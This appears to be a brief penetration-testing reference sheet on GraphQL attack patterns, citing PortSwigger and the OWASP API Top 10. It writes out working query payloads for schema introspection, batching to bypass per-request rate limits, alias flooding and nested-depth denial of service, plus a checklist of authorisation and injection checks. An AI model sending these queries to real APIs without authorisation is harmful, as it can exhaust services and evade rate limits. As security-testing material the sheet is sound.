# graphql-attacks — Reference: query patterns

Load on demand. PortSwigger GraphQL topic, OWASP API Top 10 (API4:2023 unbounded resource consumption).

## Key queries

```graphql
# introspection
{ __schema { types { name fields { name } } } }
# field suggestion (typo)
{ userr { id } }
# batching (array of queries) — bypasses per-request rate limits
[ { "query": "{ me { email } }" }, { "query": "{ me { email } }" } ]
# alias flooding
{ a1: me { email } a2: me { email } ... a100: me { email } }
# depth DoS (no depth limit)
{ me { friends { friends { friends { friends { id } } } } } }
```

## Checks
n- introspection on in prod; suggestions leaking fields; batch/alias vs rate limit; depth cost (time/size growth); per-field authz (admin fields as low-priv); injection in string args → sqli/nosqli handoff.

## Tools

curl POST JSON, Burp Repeater, graphql-cop (introspection checker), Altair/GraphiQL for exploration.

## Best-in-field reading

See `../RESOURCES.md`.
